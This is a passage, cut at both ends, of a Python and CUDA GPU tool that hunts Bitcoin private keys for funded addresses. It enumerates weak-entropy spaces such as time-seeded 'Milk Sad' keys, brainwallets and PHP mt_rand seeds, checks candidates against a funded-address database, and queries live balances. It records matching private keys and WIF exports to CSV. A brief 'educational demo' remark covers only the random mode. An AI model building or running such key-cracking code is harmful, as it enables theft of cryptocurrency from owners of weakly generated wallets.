                for (int i = 0; i < 60; i++) out60[j * 60 + i] = 0;
            }
            continue;
        }
        unsigned char hc[20], hu[20], hsh[20];
        hash3(ax, ay, hc, hu, hsh);
        if (out60) {
            #pragma unroll
            for (int i = 0; i < 20; i++) {
                out60[j * 60 + i] = hc[i];
                out60[j * 60 + 20 + i] = hu[i];
                out60[j * 60 + 40 + i] = hsh[i];
            }
            continue;
        }
        if (n20 == 0) continue;  // bench 模式：纯生成不查库
        if (db20_contains(db20, n20, hc))  record_hit(kj, 0, hit_count, hits, max_hits);
        if (db20_contains(db20, n20, hu))  record_hit(kj, 1, hit_count, hits, max_hits);
        if (db20_contains(db20, n20, hsh)) record_hit(kj, 2, hit_count, hits, max_hits);
    }
}

// 自检 c2：步进扫描对拍。每线程输出 STRIDE x 60B（跳过的候选全 0）
extern "C" __global__ void test_stride(const u32* ks, const u32* gtab,
                                       unsigned char* out, u32 nthreads) {
    u32 idx = blockIdx.x * blockDim.x + threadIdx.x;
    if (idx >= nthreads) return;
    stride_scan(ks + (size_t)idx * 8, gtab, NULL, 0, NULL, NULL, 0,
                out + (size_t)idx * STRIDE * 60);
}

// 正式碰撞：随机起点 + 步进扫描 + Montgomery 批量求逆
extern "C" __global__ void hunt(const u32* ks, const u32* gtab,
                                const unsigned char* db20, u64 n20,
                                u32* hit_count, u32* hits, u32 max_hits, u32 nthreads) {
    u32 idx = blockIdx.x * blockDim.x + threadIdx.x;
    if (idx >= nthreads) return;
    stride_scan(ks + (size_t)idx * 8, gtab, db20, n20, hit_count, hits, max_hits, NULL);
}
"""


# ----------------------------------------------------------------------
# 主机侧：limb 转换 / G 表 / 编译
# ----------------------------------------------------------------------
def int_to_limbs(x: int):
    return [(x >> (32 * i)) & 0xFFFFFFFF for i in range(8)]


def limbs_to_int(limbs) -> int:
    return sum(int(v) << (32 * i) for i, v in enumerate(limbs))


def keys_to_np(ks) -> np.ndarray:
    """私钥 int 列表 -> (n,8) uint32 小端 limb 数组。"""
    return np.array([int_to_limbs(k) for k in ks], dtype=np.uint32)


def build_g_table_np() -> np.ndarray:
    """复用 btc_key 的固定基点表 -> (64,16,16) uint32（[窗][digit][x8|y8]）。"""
    btc_key._build_g_table()
    tbl = np.zeros((64, 16, 16), dtype=np.uint32)
    for w in range(64):
        for d in range(1, 16):
            x, y = btc_key._G_TABLE[w][d]
            tbl[w, d, :8] = int_to_limbs(x)
            tbl[w, d, 8:] = int_to_limbs(y)
    return tbl


_MODULE_CACHE = {}


def compile_cuda(stride: int = 128):
    """NVRTC 编译。优先显式 -arch=sm_120 原生 SASS（需 NVRTC >= 12.8）；
    失败则回退：cupy 自选 arch / _use_ptx=True（compute_90 PTX 驱动 JIT）。"""
    if stride in _MODULE_CACHE:
        return _MODULE_CACHE[stride]
    from cupy.cuda import nvrtc
    src = CUDA_SRC.replace("// @STRIDE_DEFINE@", f"#define STRIDE {stride}")
    ver = nvrtc.getVersion()
    errors = []
    attempts = []
    if ver >= (12, 8):
        attempts.append((("-arch=sm_120",), "native sm_120 SASS"))
        attempts.append(((), "cupy default arch"))
    else:
        attempts.append(((), "PTX compute_90 (driver JIT)"))
    for opts, desc in attempts:
        try:
            if desc.startswith("PTX"):
                _cp_compiler._use_ptx = True  # 须在首次编译前设置
            mod = cp.RawModule(code=src, options=opts)
            # 步进扫描每线程局部数组 4 x STRIDE x 32B（XS/YS/ZS/PS）+ 寄存器
            # 溢出，默认栈仅 1024B，必须提高 cudaLimitStackSize(=0)，否则非法
            # 地址。实测 STRIDE=128 需要 ~64KB（16KB 数组 + 大量 spill），只升不降。
            stack = stride * 128 + 64 * 1024
            if cp.cuda.runtime.deviceGetLimit(0) < stack:
                cp.cuda.runtime.deviceSetLimit(0, stack)  # cudaLimitStackSize
            print(f"[OK] CUDA compiled (NVRTC {ver[0]}.{ver[1]}, {desc}, STRIDE={stride}"
                  f", stack>={stack // 1024}KB/thread)")
            _MODULE_CACHE[stride] = mod
            return mod
        except Exception as e:
            errors.append(f"{desc}: {type(e).__name__}: {str(e)[:300]}")
    print("[WARN] NVRTC compile failed:\n  " + "\n  ".join(errors))
    raise RuntimeError("CUDA compile failed")


def launch(kern, n: int, args):
    grid = (n + BLOCK_SIZE - 1) // BLOCK_SIZE
    kern((grid,), (BLOCK_SIZE,), args)


# ----------------------------------------------------------------------
# 随机私钥批次（主机生成，numpy PCG64，全 256 位空间均匀）
# ----------------------------------------------------------------------
def gen_key_batch(rng: np.random.Generator, n: int, stride: int = 1) -> np.ndarray:
    """生成 n 个随机起点 k0 ∈ [1, N-1-stride]（步进扫描 k0..k0+stride-1 不跨 N），
    返回 (n,8) uint32 小端 limb。"""
    bound = np.array(int_to_limbs(N - stride), dtype=np.uint32)
    keys = rng.integers(0, 1 << 32, size=(n, 8), dtype=np.uint32)
    while True:
        # 向量式字典序比较 keys > N-1-stride（概率约 2^-128，正常永不触发）
        ge = np.zeros(n, dtype=bool)
        decided = np.zeros(n, dtype=bool)
        for i in range(7, -1, -1):
            lt = (~decided) & (keys[:, i] < bound[i])
            gt = (~decided) & (keys[:, i] > bound[i])
            ge |= gt
            decided |= lt | gt
        ge |= ~decided                       # k == bound
        bad = ge | ~keys.any(axis=1)         # 或 k == 0
        if not bad.any():
            return keys
        keys[bad] = rng.integers(0, 1 << 32, size=(int(bad.sum()), 8), dtype=np.uint32)


# ----------------------------------------------------------------------
# v3: 密钥空间调度（key_spaces.py 集成）
# 设计：GPU 稳态 ~100 Mkeys/s，弱熵空间（time_mt ~10万/s）生成慢但总量小可
# 完全枚举 → 不混入每批，按 launch 轮巡：每次 launch 只跑一个空间，调度权重
# = launch 次数占比。uniform/puzzle 用 numpy 向量化快速生成（沿用 gen_key_batch
# 快速路径）；弱熵空间用 key_spaces 提供者按自然速率攒 ~0.4s 一批。
# ----------------------------------------------------------------------
_PUZZLE_BITS = np.array([67, 71, 72, 75, 80, 85, 90, 95, 100, 105, 110, 115, 120])


def gen_puzzle_batch(rng: np.random.Generator, n: int) -> np.ndarray:
    """谜题区间 [2^(i-1), 2^i) 内向量化随机起点，(n,8) uint32 小端 limb。
    允许 k0+stride 微越 2^i（最多 128 个键，仍是合法私钥，无碍）。"""
    keys = rng.integers(0, 1 << 32, size=(n, 8), dtype=np.uint32)
    bits = rng.choice(_PUZZLE_BITS, size=n)
    for i in np.unique(bits):
        idx = np.nonzero(bits == i)[0]
        b = int(i) - 1                  # 最高有效位位置
        limb, off = b // 32, b % 32
        keys[idx, limb + 1:] = 0        # 清掉 >= 2^(i-1) 的高位
        keys[idx, limb] &= np.uint32((1 << off) - 1) if off else np.uint32(0)
        keys[idx, limb] |= np.uint32(1 << off)  # 置 bit(i-1) → k ∈ [2^(i-1), 2^i)
    return keys


class SpaceScheduler:
    """按 launch 轮巡调度密钥空间：每次 launch 只跑一个空间的批次。

    next_batch() -> (keys_np (m,8) uint32 小端 limb, space_name,
                     keys_list|None, tags|None)
    uniform/puzzle 走向量化快速生成（m = nthreads）；弱熵空间用 key_spaces
    提供者按自然速率生成，一批攒 slow_budget 秒（上限 nthreads），命中可用
    keys_list/tags 回溯来源。
    """

    def __init__(self, spec: str, file_path: str, rng: np.random.Generator,
                 nthreads: int, stride: int, slow_budget: float = 0.4,
                 cursors: dict = None):
        from key_spaces import (SmallIntSpace, TimeMTSpace, TimeShaSpace,
                                BrainwalletSpace, PatternSpace, FileSpace,
                                PhpMtSpace)
        registry = {"small_int": SmallIntSpace, "time_mt": TimeMTSpace,
                    "time_sha": TimeShaSpace, "brainwallet": BrainwalletSpace,
                    "php_mt": PhpMtSpace, "pattern": PatternSpace}
        if file_path:
            registry["file"] = lambda: FileSpace(file_path)
        if not spec:
            items = list(DEFAULT_WEIGHTS.items())
        else:
            items = []
            for part in spec.split(","):
                name, _, w = part.partition(":")
                items.append((name.strip(), float(w) if w.strip() else 1.0))
        self.names, self.probs, self.providers = [], [], {}
        for name, w in items:
            if name not in ("uniform", "puzzle") and name not in registry:
                raise ValueError(f"未知空间: {name}，可选: uniform/puzzle/{list(registry)}")
            self.names.append(name)
            self.probs.append(w)
            if name in registry:
                self.providers[name] = registry[name]()
        # 恢复弱熵空间游标（确定性枚举续扫，不重不漏）
        if cursors:
            for name, c in cursors.items():
                if name in self.providers:
                    self.providers[name].set_cursor(c)
        self.probs = np.array(self.probs) / sum(self.probs)
        self.rng = rng
        self.nthreads = nthreads
        self.stride = stride
        self.slow_budget = slow_budget

    def describe(self) -> str:
        return ",".join(f"{n}:{w:g}" for n, w in zip(self.names, self.probs))

    def get_cursors(self, pending=None) -> dict:
        """各弱熵空间的确定性枚举游标（随机空间自动跳过）。

        pending=(space_name, n)：已预取但 GPU 未 launch 的批次。保存前
        临时回退该空间的游标，使崩溃/退出后重启至多重复扫一批、不漏扫
        （流水线末批否则会被跳过）。读取后恢复原游标，不影响后续生成。"""
        restore = None
        if pending and pending[1] and pending[0] in self.providers:
            p = self.providers[pending[0]]
            restore = (p, p.get_cursor())
            p.rewind(pending[1])
        curs = {name: p.get_cursor() for name, p in self.providers.items()
                if p.get_cursor() is not None}
        if restore:
            restore[0].set_cursor(restore[1])
        return curs

    def next_batch(self):
        name = self.names[self.rng.choice(len(self.names), p=self.probs)]
        if name == "uniform":
            return (gen_key_batch(self.rng, self.nthreads, self.stride),
                    name, None, None)
        if name == "puzzle":
            return gen_puzzle_batch(self.rng, self.nthreads), name, None, None
        # 弱熵空间：按自然速率攒 slow_budget 秒一批（别让 GPU 空转超 1 秒）
        space = self.providers[name]
        keys, tags = [], []
        t0 = time.time()
        while len(keys) < self.nthreads:
            k, t = space.next_keys(min(4096, self.nthreads - len(keys)))
            keys.extend(k)
            tags.extend(t)
            if time.time() - t0 >= self.slow_budget:
                break
        arr = keys_to_limbs(keys).view(np.uint32).reshape(len(keys), 8)
        return arr, name, keys, tags


def tag_hit(k: int, space_name: str, keys_list, tags, stride: int) -> str:
    """命中回溯：在当批 bases 中定位 0 <= (k - base) mod N < stride 者，返回
    extra 串（格式 space=xxx tag=yyy）。小空间命中时按 tag 规则重算私钥并与
    GPU 回传值核对（目前实现 time_mt：从 tag 中的时间戳重算 Milk Sad 密钥）。"""
    if keys_list is None:
        return f"space={space_name}"
    for base, tag in zip(keys_list, tags):
        if (k - base) % N < stride:
            if space_name == "time_mt" and "@" in tag:  # 按 tag 重算核对
                ts = int(tag.split("@")[1])
                ref = random.Random(ts).getrandbits(256) % (N - 1) + 1
                if (k - ref) % N >= stride:
                    print(f"[WARN] tag traceback check failed: k={k:064x} tag={tag}")
                    return f"space={space_name}"
            return f"space={space_name} tag={tag}"
    return f"space={space_name}"


# ----------------------------------------------------------------------
# 离线自检：全部与 btc_key 对拍
# ----------------------------------------------------------------------
def selftest(args):
    stride = args.stride
    t0 = time.time()
    mod = compile_cuda(stride)
    print(f"[OK] compile done ({time.time() - t0:.1f}s)")
    gtab = cp.asarray(build_g_table_np())

    # ---- a. 域运算对拍（随机 1000 组 + 边界值） ----
    rng = random.Random(20260813)
    pairs = [(0, 0), (0, 1), (1, 0), (1, 1), (P - 1, P - 1), (P - 1, 1),
             (1, P - 1), (P - 2, P - 2), (P - 2, 977), (2 ** 255, 2 ** 255 - 1),
             (P - 1, 2), (12345, 67890), (0xFFFFFFFF, 0xFFFFFFFF)]
    pairs += [(rng.randrange(P), rng.randrange(P)) for _ in range(1000)]
    inp = np.array([int_to_limbs(a) + int_to_limbs(b) for a, b in pairs],
                   dtype=np.uint32)
    out = cp.zeros((len(pairs), 40), dtype=cp.uint32)
    launch(mod.get_function("test_field"), len(pairs), (cp.asarray(inp), out,
                                                        np.uint32(len(pairs))))
    got = out.get()
    for i, (a, b) in enumerate(pairs):
        row = got[i]
        checks = ((a * b) % P, (a * a) % P, (a + b) % P, (a - b) % P,
                  pow(a, P - 2, P))
        for j, want in enumerate(checks):
            g = limbs_to_int(row[j * 8:(j + 1) * 8])
            assert g == want, f"field 对拍失败 #{i} op{j}: a={a:x} b={b:x}"
    print(f"[OK] selftest a: GPU mul/sqr/add/sub/mod_inv == Python"
          f" ({len(pairs)} pairs x 5 ops, incl 0/1/P-1/P-2 edges)")

    # ---- b. k*G 对拍（随机 200 个 + 边界） ----
    ks = [1, 2, 3, 0xFFFF, 2 ** 128, 2 ** 255, N - 1, N - 2, N // 2,
          0xDEADBEEFCAFEBABE,
          int("FFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFEBAAEDCE6AF48A03BBFD25E8CD0364140", 16)]
    ks += [rng.randrange(1, N) for _ in range(200)]
    out = cp.zeros((len(ks), 16), dtype=cp.uint32)
    launch(mod.get_function("test_mulg"), len(ks),
           (cp.asarray(keys_to_np(ks)), gtab, out, np.uint32(len(ks))))
    got = out.get()
    for i, k in enumerate(ks):
        x, y = scalar_mult(k)
        gx, gy = limbs_to_int(got[i, :8]), limbs_to_int(got[i, 8:])
        assert (gx, gy) == (x, y), f"k*G 对拍失败: k={k:x}"
    print(f"[OK] selftest b: GPU k*G == btc_key.scalar_mult"
          f" ({len(ks)} keys, incl k=1, N-1, N-2 edges)")

    # ---- c. hash160 对拍（含私钥 1 的公开已知向量） ----
    ks = [1, 2, 3, N - 1] + [rng.randrange(1, N) for _ in range(60)]
    out = cp.zeros((len(ks), 60), dtype=cp.uint8)
    launch(mod.get_function("test_hashes"), len(ks),
           (cp.asarray(keys_to_np(ks)), gtab, out, np.uint32(len(ks))))
    got = out.get()
    for i, k in enumerate(ks):
        point = scalar_mult(k)
        pub_c = point_to_public_key(point, compressed=True)
        pub_u = point_to_public_key(point, compressed=False)
        want = (hash160(pub_c) + hash160(pub_u)
                + hash160(b"\x00\x14" + hash160(pub_c)))
        assert bytes(got[i]) == want, f"hash160 对拍失败: k={k:x}"
    assert bytes(got[0, :20]).hex() == "751e76e8199196d454941c45d1b3a323f1433bd6"
    print(f"[OK] selftest c: GPU hash160 (compressed/uncompressed/P2SH-P2WPKH) match"
          f" ({len(ks)} keys; privkey 1 -> 751e76e8...33bd6 known vector OK)")

    # ---- c2. 步进扫描对拍：线程从 k0 出发第 j 个候选 == CPU 侧 (k0+j mod N) ----
    # 含跨 N 边界（k0 = N-2 时 j=2 的候选 wrap 到 0 被跳过，j=3 起自愈为 1,2,...）
    k0s = [1, 2, N - 2, N - 1, N - 3, N // 7] + [rng.randrange(1, N - stride)
                                                 for _ in range(16)]
    out = cp.zeros((len(k0s), stride * 60), dtype=cp.uint8)
    launch(mod.get_function("test_stride"), len(k0s),
           (cp.asarray(keys_to_np(k0s)), gtab, out, np.uint32(len(k0s))))
    got = out.get().reshape(len(k0s), stride, 60)
    n_checked = 0
    for i, k0 in enumerate(k0s):
        for j in range(stride):
            kj = k0 + j
            if kj >= N:
                kj -= N
            if kj == 0:  # wrap 到 0：kernel 跳过（输出全 0）
                assert not got[i, j].any(), f"k0={k0:x} j={j} 应跳过"
                continue
            point = scalar_mult(kj)
            pub_c = point_to_public_key(point, compressed=True)
            pub_u = point_to_public_key(point, compressed=False)
            want = (hash160(pub_c) + hash160(pub_u)
                    + hash160(b"\x00\x14" + hash160(pub_c)))
            assert bytes(got[i, j]) == want, f"步进对拍失败: k0={k0:x} j={j}"
            n_checked += 1
    print(f"[OK] selftest c2: stride scan + Montgomery batch inversion match"
          f" ({len(k0s)} threads x {stride} steps = {n_checked} candidates, incl cross-N wrap)")

    # ---- d. 端到端：合成库必须命中并回传私钥（步进扫描模式） ----
    # 库含 k=1005 的 h_c、k=5077 的 h_u、k=1000+stride-1 的 h_sh + 随机填充
    def h_of(k, which):
        point = scalar_mult(k)
        pub_c = point_to_public_key(point, compressed=True)
        pub_u = point_to_public_key(point, compressed=False)
        return (hash160(pub_c), hash160(pub_u),
                hash160(b"\x00\x14" + hash160(pub_c)))[which]

    targets = [(1005, 0), (5077, 1), (1000 + stride - 1, 2)]
    entries = [h_of(k, w) for k, w in targets]
    entries += [secrets.token_bytes(20) for _ in range(999)]
    db = np.frombuffer(b"".join(sorted(entries)), dtype=np.uint8).copy()
    db_gpu = cp.asarray(db)
    batch = [1000, 5000] + [rng.randrange(1, N - stride) for _ in range(1022)]
    hit_count = cp.zeros(1, dtype=cp.uint32)
    hits = cp.zeros(MAX_HITS_PER_LAUNCH * 9, dtype=cp.uint32)
    launch(mod.get_function("hunt"), len(batch),
           (cp.asarray(keys_to_np(batch)), gtab, db_gpu,
            np.uint64(len(entries)), hit_count, hits,
            np.uint32(MAX_HITS_PER_LAUNCH), np.uint32(len(batch))))
    cnt = int(hit_count.get()[0])
    buf = hits.get().reshape(-1, 9)
    found = {(limbs_to_int(buf[i, :8]), int(buf[i, 8]))
             for i in range(min(cnt, MAX_HITS_PER_LAUNCH))}
    assert set(targets) <= found, f"端到端命中缺失: cnt={cnt} found={found}"
    assert cnt == 3, f"命中数应为 3，实际 {cnt}"
    print(f"[OK] selftest d: e2e synthetic DB hits correct (stride scan: "
          + ", ".join(f"k={k}->cand{w}" for k, w in targets) + ", privkeys returned OK)")

    # ---- e. 密钥空间集成：每空间基起点 GPU 派生 == CPU derive_address_keys ----
    from key_spaces import (SmallIntSpace, TimeMTSpace, TimeShaSpace,
                            BrainwalletSpace, PatternSpace, FileSpace,
                            PhpMtSpace)
    np_rng = np.random.default_rng(7)
    space_batches = {
        "uniform": [limbs_to_int(r) for r in gen_key_batch(np_rng, 4, stride)],
        "puzzle": [limbs_to_int(r) for r in gen_puzzle_batch(np_rng, 4)],
    }
    for name, cls in (("small_int", SmallIntSpace), ("time_mt", TimeMTSpace),
                      ("time_sha", TimeShaSpace), ("brainwallet", BrainwalletSpace),
                      ("php_mt", PhpMtSpace), ("pattern", PatternSpace)):
        ks, tgs = cls().next_keys(4)
        assert all(t.startswith(name) for t in tgs), f"{name} tag 格式异常"
        space_batches[name] = ks
    with tempfile.NamedTemporaryFile("w", suffix=".txt", delete=False) as f:
        for i in range(3):
            f.write(f"{0xC0FFEE + i:064x}\n")
        file_path = f.name
    try:
        ks, tgs = FileSpace(file_path).next_keys(4)  # 3 条循环读（内部 +1 规范化）
        assert ks[0] == 0xC0FFEE + 1 and ks[3] == 0xC0FFEE + 1
        space_batches["file"] = ks
    finally:
        os.unlink(file_path)
    js_check = sorted({0, stride // 3, stride - 1})  # 每 batch 抽查 k0 和 k0+j
    for name, k0s in space_batches.items():
        if name == "puzzle":  # 区间合法性
            assert all((1 << 66) <= k < (1 << 121) for k in k0s)
        out = cp.zeros((len(k0s), stride * 60), dtype=cp.uint8)
        launch(mod.get_function("test_stride"), len(k0s),
               (cp.asarray(keys_to_np(k0s)), gtab, out, np.uint32(len(k0s))))
        got = out.get().reshape(len(k0s), stride, 60)
        for i, k0 in enumerate(k0s):
            for j in js_check:
                kj = k0 + j
                if kj >= N:
                    kj -= N
                if kj == 0:
                    continue
                _, _, keys5 = derive_address_keys(kj)
                d = {t: kk for t, kk in keys5}
                want = (d["p2pkh_compressed"] + d["p2pkh_uncompressed"]
                        + d["p2sh_p2wpkh"])
                assert bytes(got[i, j]) == want, \
                    f"空间 {name} 派生不一致: k0={k0:x} j={j}"
        print(f"[OK] selftest e: space {name:11s} GPU derive == CPU"
              f" ({len(k0s)} bases x {len(js_check)} sampled steps)")

    # ---- f. 端到端：time_mt 已知时间戳种子命中 + tag 回溯核对 ----
    ts = 1500000000
    k_mt = random.Random(ts).getrandbits(256) % (N - 1) + 1  # Milk Sad 密钥
    hit_key = k_mt + 3                                       # 步进窗口内
    entries = [h_of(hit_key, 0)] + [secrets.token_bytes(20) for _ in range(999)]
    db_gpu = cp.asarray(np.frombuffer(b"".join(sorted(entries)),
                                      dtype=np.uint8).copy())
    batch = [k_mt] + [rng.randrange(1, N - stride) for _ in range(1023)]
    batch_tags = [f"time_mt@{ts}"] + ["time_mt@0"] * 1023
    hit_count = cp.zeros(1, dtype=cp.uint32)
    hits = cp.zeros(MAX_HITS_PER_LAUNCH * 9, dtype=cp.uint32)
    launch(mod.get_function("hunt"), len(batch),
           (cp.asarray(keys_to_np(batch)), gtab, db_gpu,
            np.uint64(len(entries)), hit_count, hits,
            np.uint32(MAX_HITS_PER_LAUNCH), np.uint32(len(batch))))
    cnt = int(hit_count.get()[0])
    buf = hits.get().reshape(-1, 9)
    found = {(limbs_to_int(buf[i, :8]), int(buf[i, 8]))
             for i in range(min(cnt, MAX_HITS_PER_LAUNCH))}
    assert (hit_key, 0) in found, f"time_mt 端到端命中缺失: {found}"
    extra = tag_hit(hit_key, "time_mt", batch, batch_tags, stride)
    assert extra == f"space=time_mt tag=time_mt@{ts}", extra
    print(f"[OK] selftest f: time_mt e2e hit + tag traceback OK"
          f" ({extra}, k={hit_key:x})")

    print("\nselftest all passed [OK]")


# ----------------------------------------------------------------------
# 基准模式：纯生成不查库，报告 keys/s
# ----------------------------------------------------------------------
def load_db_gpu(data_dir: str):
    """加载 funded20.bin 到显存，返回 (db_gpu, n20)。"""
    db_path = os.path.join(data_dir, "funded20.bin")
    if not os.path.exists(db_path):
        raise SystemExit(f"[WARN] 地址库不存在: {db_path}（先运行 keyhunt.py 建库）")
    t0 = time.time()
    db_np = np.fromfile(db_path, dtype=np.uint8)
    n20 = len(db_np) // 20
    db_gpu = cp.asarray(db_np)
    free_b, total_b = cp.cuda.Device().mem_info
    print(f"[OK] address DB loaded to VRAM: {n20:,} 20B keys ({len(db_np) / 1e9:.2f} GB,"
          f" took {time.time() - t0:.1f}s) | VRAM free {free_b / 1e9:.1f}/{total_b / 1e9:.1f} GB")
    return db_gpu, n20


def bench(args):
    stride = args.stride
    mod = compile_cuda(stride)
    gtab = cp.asarray(build_g_table_np())
    if args.bench_db:
        db_gpu, n20 = load_db_gpu(args.data_dir)  # 全流程（含查库）
    else:
        db_gpu, n20 = cp.zeros(20, dtype=cp.uint8), 0  # n20=0 -> kernel 跳过查库
    hit_count = cp.zeros(1, dtype=cp.uint32)
    hits = cp.zeros(8, dtype=cp.uint32)
    kern = mod.get_function("hunt")
    rng = np.random.default_rng(secrets.randbelow(1 << 63))
    n_cand = args.keys_per_launch                      # 每次 launch 的候选数
    nthreads = max(1, n_cand // stride)
    n_cand = nthreads * stride

    print(f"[OK] bench mode: {n_cand:,} candidates/launch = {nthreads:,} threads x {stride} steps"
          f", block={BLOCK_SIZE}, db_lookup={'on' if args.bench_db else 'off'}, warmup 2 batches...")

    def one_launch():
        keys = gen_key_batch(rng, nthreads, stride)
        launch(kern, nthreads, (cp.asarray(keys), gtab, db_gpu, np.uint64(n20),
                                hit_count, hits, np.uint32(8), np.uint32(nthreads)))

    for _ in range(2):  # 预热（含 JIT）
        one_launch()
    cp.cuda.Device().synchronize()

    total = 0
    t0 = time.time()
    while time.time() - t0 < args.bench_seconds:
        one_launch()
        cp.cuda.Device().synchronize()  # 每批同步，防止主机超前排队导致计时失真
        total += n_cand
    el = time.time() - t0
    print(f"[OK] bench result: {total:,} candidates / {el:.1f}s = "
          f"{total / el:,.0f} keys/s ({total / el / 1e6:.2f} Mkeys/s"
          f", {total * 3 / el / 1e6:.2f} Maddr-keys/s)")


# ----------------------------------------------------------------------
# 正式碰撞模式
# ----------------------------------------------------------------------
# 原始命中 CSV 列：与 keyhunt 主 CSV 对齐且更全（含全部 5 类派生地址）。
# 末尾 4 列（命中地址/余额/tx_count）落盘时留空，API 确认后由
# update_raw_balance 原子回填。
RAW_HEADER = ["timestamp", "space", "cand", "extra",
              "privkey_hex", "wif_compressed", "wif_uncompressed",
              "pubkey_compressed", "pubkey_uncompressed",
              "addr_p2pkh_compressed", "addr_p2pkh_uncompressed",
              "addr_p2sh_p2wpkh", "addr_p2wpkh", "addr_p2tr",
              "matched_address", "balance_sat", "balance_btc", "tx_count"]


def log_raw_hit(out_path: str, k: int, cand: int, space: str, extra: str):
    """GPU 库命中即刻落盘（在 CPU 复核 / API 确认之前），防崩溃/重启丢失。
    写到 <out>_raw.csv，每次 open/append/close 保证立即刷盘。"""
    path = out_path[:-4] + "_raw.csv" if out_path.endswith(".csv") \
        else out_path + "_raw.csv"
    new = not os.path.exists(path) or os.path.getsize(path) == 0
    pub_c, pub_u, keys5 = derive_address_keys(k)
    addrs = {t: address_from_key(t, key) for t, key in keys5}
    with open(path, "a", newline="", encoding="utf-8") as f:
        w = csv.writer(f)
        if new:
            w.writerow(RAW_HEADER)
        w.writerow([datetime.now().isoformat(timespec="seconds"),
                    space, CAND_NAMES.get(cand, str(cand)), extra,
                    f"{k:064x}",
                    private_key_to_wif(k, True), private_key_to_wif(k, False),
                    pub_c, pub_u,
                    addrs["p2pkh_compressed"], addrs["p2pkh_uncompressed"],
                    addrs["p2sh_p2wpkh"], addrs["p2wpkh"], addrs["p2tr"],
                    "", "", "", ""])  # 余额列待 API 确认后回填


def update_raw_balance(out_path: str, k: int, confirms: list):
    """API 确认后回填 raw CSV 末尾 4 列（命中地址/余额/tx_count）。
    confirms: [(address, info), ...]，多个命中地址用 ; 连接。tmp+replace 原子写。"""
    path = out_path[:-4] + "_raw.csv" if out_path.endswith(".csv") \
        else out_path + "_raw.csv"
    try:
        with open(path, newline="", encoding="utf-8") as f:
            rows = list(csv.reader(f))
    except OSError:
        return
    khex = f"{k:064x}"
    addrs = ";".join(a for a, _ in confirms)
    sats = ";".join(str(i["balance_sat"]) for _, i in confirms)
    btcs = ";".join(f"{i['balance_sat'] / 1e8:.8f}" for _, i in confirms)
    txs = ";".join(str(i["tx_count"]) for _, i in confirms)
    changed = False
    for r in rows[1:]:
        if len(r) >= 5 and r[4] == khex:
            r += [""] * (len(RAW_HEADER) - len(r))  # 兼容旧 14 列格式
            r[-4:] = [addrs, sats, btcs, txs]
            changed = True
    if changed:
        rows[0] = RAW_HEADER
        tmp = path + ".tmp"
        with open(tmp, "w", newline="", encoding="utf-8") as f:
            csv.writer(f).writerows(rows)
        os.replace(tmp, path)


def confirm_and_record(hit_k: int, cand: int, db: FundedDB,
                       checker: BalanceChecker, recorder: HitRecorder,
                       method: str = "gpu_random",
                       extra: str = "") -> int:
    """CPU 侧复核 GPU 命中：重新派生全部 5 键、本地库确认、API 查余额、写 CSV。
    返回有效命中数。"""
    pub_c, pub_u, keys5 = derive_address_keys(hit_k)
    matched = [(t, k) for t, k in keys5 if len(k) == 20 and k in db]
    if not matched:
        print(f"[WARN] GPU hit but CPU recheck not confirmed (possible bug): "
              f"k={hit_k:064x} cand={CAND_NAMES.get(cand)}")
        return 0
    valid = 0
    confirms = []  # [(address, info)]，循环结束后回填 raw CSV 余额列
    for addr_type, key in matched:
        addr = address_from_key(addr_type, key)
        while True:
            try:
                info = checker.query(addr)
                break
            except RuntimeError as e:
                print(f"[WARN] balance confirm query failed: {e}, retry in 30s...")
                time.sleep(30)
        confirms.append((addr, info))
        zero = info["balance_sat"] <= 0
        hit = {"method": method,
               "extra": (f"{extra} cand={CAND_NAMES.get(cand, str(cand))}".strip()
                         + (" zero_balance" if zero else "")),
               "privkey_hex": f"{hit_k:064x}",
               "wif_compressed": private_key_to_wif(hit_k, True),
               "wif_uncompressed": private_key_to_wif(hit_k, False),
               "pubkey_compressed": pub_c, "pubkey_uncompressed": pub_u,
               "address": addr, "address_type": addr_type}
        recorder.record(make_hit_row(hit, info))  # 0 余额也落盘备查
        if not zero:
            valid += 1
            print(f"[HIT] balance {info['balance_sat'] / 1e8:.8f} BTC @ {addr}"
                  f" ({addr_type}) | cand={CAND_NAMES.get(cand)} | written to CSV")
        else:
            print(f"[OK] DB hit but live balance is 0 (spent after dump): {addr}, "
                  f"written to CSV for reference (extra has zero_balance flag)")
    if confirms:
        update_raw_balance(recorder.path, hit_k, confirms)
    return valid


def run_hunt(args):
    stride = args.stride
    mod = compile_cuda(stride)
    gtab = cp.asarray(build_g_table_np())
    db_gpu, n20 = load_db_gpu(args.data_dir)

    db_local = FundedDB(args.data_dir)  # CPU 复核用 mmap
    db_local.open()
    state = load_state(args.state)
    recorder = HitRecorder(args.out)
    checker = BalanceChecker(min_interval=0.2)
    rng = np.random.default_rng(secrets.randbelow(1 << 63))

    kern = mod.get_function("hunt")
    hit_count = cp.zeros(1, dtype=cp.uint32)
    hits_gpu = cp.zeros(MAX_HITS_PER_LAUNCH * 9, dtype=cp.uint32)

    nthreads = max(1, args.keys_per_launch // stride)
    n_cand = nthreads * stride
    sched = SpaceScheduler(args.spaces, args.spaces_file, rng, nthreads, stride,
                           cursors=state.get("space_cursors"))
    print(f"[OK] GPU hunt started | {n_cand:,} candidates/launch = {nthreads:,} threads x {stride} steps"
          f" | out: {args.out}")
    print(f"[OK] key space schedule (round-robin per launch, weight=launch share): {sched.describe()}")
    cursors = sched.get_cursors()
    if cursors:
        print(f"[OK] weak-entropy space cursors (resume points): "
              + ", ".join(f"{k}={v:,}" for k, v in cursors.items()))
    print(f"[OK] history total keys {state['total_keys']:,} | hits {state['hits']}")
    print("[OK] hint: random hit probability ~10^-75, educational demo. Ctrl+C to stop.")

    session_keys = 0
    session_hits = 0
    space_counts: dict = {}
    t_start = time.time()
    last_report = t_start
    seconds_mark = t_start

    # 预取第一批；之后每批在 GPU 运行期间预生成下一批（CPU/GPU 流水线）
    keys, space_name, keys_list, tags = sched.next_batch()
    try:
        while True:
            if args.limit and session_keys >= args.limit:
                break
            m = keys.shape[0]
            hit_count = cp.zeros(1, dtype=cp.uint32)  # 新分配（避免 .fill 触发 cupy 编译）
            launch(kern, m, (cp.asarray(keys), gtab, db_gpu, np.uint64(n20),
                             hit_count, hits_gpu,
                             np.uint32(MAX_HITS_PER_LAUNCH), np.uint32(m)))
            next_batch = sched.next_batch()   # GPU 运行期间 CPU 预生成下一批
            cnt = int(hit_count.get()[0])     # 同步点
            n_c = m * stride
            session_keys += n_c
            space_counts[space_name] = space_counts.get(space_name, 0) + n_c
            state["per_method"][f"gpu_{space_name}"] = \
